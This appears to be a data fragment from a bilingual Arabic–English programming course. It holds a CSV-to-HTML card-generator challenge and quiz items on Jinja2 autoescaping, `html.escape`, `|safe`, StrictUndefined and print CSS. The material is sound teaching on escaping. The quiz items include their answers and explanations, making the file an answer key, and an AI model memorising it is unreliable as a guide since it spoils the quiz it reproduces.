  challenge: B('اصنع مولد شهادات أو بطاقات أسعار: ملف CSV فيه عشرون اسماً، وقالب واحد، والناتج صفحة HTML واحدة تُطبع بحيث تكون كل بطاقة في مكانها ولا تنقسم بين صفحتين، ثماني بطاقات في ورقة A4. وضع في الأسماء واحداً فيه `<b>` وآخر فيه `&` لتتأكد من التنظيف.',
    'Make a maker of certificates or price cards: a CSV file with twenty names, one template, and as output one HTML page that prints with each card in its place and none split over two pages, eight cards on a sheet of A4. Put a `<b>` in one of the names and an `&` in another, to be sure of the escaping.'),
  quiz: [
    Q(B('أين تنظف اسم العميل بـ `escape`؟', 'Where do you pass a customer’s name through `escape`?'), [B('عند كتابته في الصفحة', 'When writing it into the page'), B('عند حفظه في قاعدة البيانات', 'When saving it to the database'), B('عند قراءته من الملف', 'When reading it from the file'), B('في المكانين معاً للأمان', 'In both places, to be safe')], B('البيانات تبقى أصلية، وقد تذهب إلى Excel أو رسالة نصية. ومرتان تظهران `&amp;` للقارئ.', 'Data stays as it is, since it may go to Excel or a text message. Twice shows `&amp;` to the reader.')),
    Q(B('ما ناتج `Environment(loader=...)` دون أي إعداد مع اسم فيه `<b>`؟', 'What does an `Environment(loader=...)` with no other setting do with a name that has a `<b>` in it?'), [B('تكتبه كما هو في الصفحة', 'Writes it as it is'), B('تنظفه دائماً قبل الكتابة', 'Always escapes it'), B('ترفع خطأً وتقف', 'Raises an error'), B('تحذف الوسم وتبقي الاسم', 'Removes the tag')], B('التنظيف مغلق في الأصل. اكتب `autoescape=True` بيدك.', 'Escaping is off to begin with. Write `autoescape=True` yourself.')),
    Q(B('القالب `report.html.j2` مع `select_autoescape()`. هل القيم تُنظف؟', 'A template `report.html.j2` with `select_autoescape()`. Are the values escaped?'), [B('لا، بسبب نهاية الاسم', 'No, because of how its name ends'), B('نعم، لأن في الاسم `.html`', 'Yes, as the name has `.html` in it'), B('نعم، لأن الدالة تنظف كل القوالب', 'Yes, it escapes in every template'), B('لا، إلا إذا كانت القيمة عدداً', 'No, unless the value is a number')], B('الدالة تنظر إلى آخر الاسم: `.html` و`.htm` و`.xml`. و`.j2` ليس منها.', 'The function looks at the end of the name: `.html`, `.htm`, `.xml`. A `.j2` is not one of them.')),
    Q(B('متى تستعمل `|safe`؟', 'When do you use `|safe`?'), [B('لقطعة HTML بنتها دالتك ونظفتها', 'For HTML that your function built and escaped'), B('لاسم العميل عندما يظهر برموز غريبة في التقرير', 'For a customer name that shows strange signs in the report'), B('لكل قيمة، حتى تعمل الصفحة أسرع', 'For every value, so that the page is faster'), B('للنص الطويل الذي كتبه الزائر', 'For a long text that a visitor wrote')], B('معناه «أنا مسؤول عن هذا النص». ولا يصح ذلك لما كتبه غيرك.', 'It means “I answer for this text”. That is never right for what others wrote.')),
    Q(B('الأشرطة الملونة ظاهرة على الشاشة وغائبة في PDF. ما السطر الذي يحلها؟', 'The coloured bars show on the screen and are missing in the PDF. Which line cures it?'), ['print-color-adjust: exact', 'break-inside: avoid', 'display: block !important', '@page { size: A4 }'], B('المتصفح لا يطبع الخلفيات في الأصل، توفيراً للحبر.', 'A browser does not print backgrounds to begin with, to save ink.')),
    Q(B('أي تنسيق تستعمل لترتيب أعمدة رسالة بريد؟', 'What do you use to arrange columns in an email?'), [B('جدول مع `style` على الخلايا', 'A table with `style` on the cells'), B('`display: grid` في `<style>`', '`display: grid` in a `<style>`'), B('ملف `style.css` مرتبط بالرسالة', 'A linked `style.css` file'), B('flexbox مع `@media`', 'flexbox with an `@media`')], B('برامج البريد تفهم CSS قليلاً ومختلفاً. والجدول القديم يعمل فيها كلها.', 'Mail programs understand little CSS, and not the same parts. The old table works in all of them.')),
    T(B('أي إعداد في `Environment` يجعل الاسم الناقص خطأً بدل فراغ؟ اكتب قيمة `undefined`.', 'Which value of `undefined` in an `Environment` makes a missing name an error and not an empty space?'), ['StrictUndefined', 'jinja2.StrictUndefined'], B('فيقف التقرير ويذكر الاسم، بدل أن يصل ناقصاً إلى المدير.', 'The report stops and gives the name, and does not reach the manager with a hole in it.')),
    T(B('ما ناتج `html.escape("R&D")`؟', 'What does `html.escape("R&D")` return?'), ['R&amp;D', "'R&amp;D'"], B('العلامة `&` تبدأ رمزاً في HTML، فتُكتب هي نفسها رمزاً.', 'An `&` starts a sign in HTML, so it is itself written as one.'), null, 'import html; print(html.escape("R&D"))'),
    O(B('رتّب خطوات تقرير بقالب.', 'Put in order the steps of a report with a template.'), [B('اقرأ البيانات', 'Read the data'), B('احسب المجاميع في بايثون', 'Work out the totals in Python'), B('خذ القالب من البيئة', 'Take the template from the environment'), B('املأه بـ `render`', 'Fill it with `render`'), B('اكتب ملفاً مؤقتاً', 'Write a temporary file'), B('استبدل به الملف القديم', 'Replace the old file with it')], B('الحساب قبل القالب، والاستبدال في النهاية حتى لا يرى أحد نصف صفحة.', 'The sums come before the template, and the replacing comes last so that nobody sees half a page.'))
  ]
};
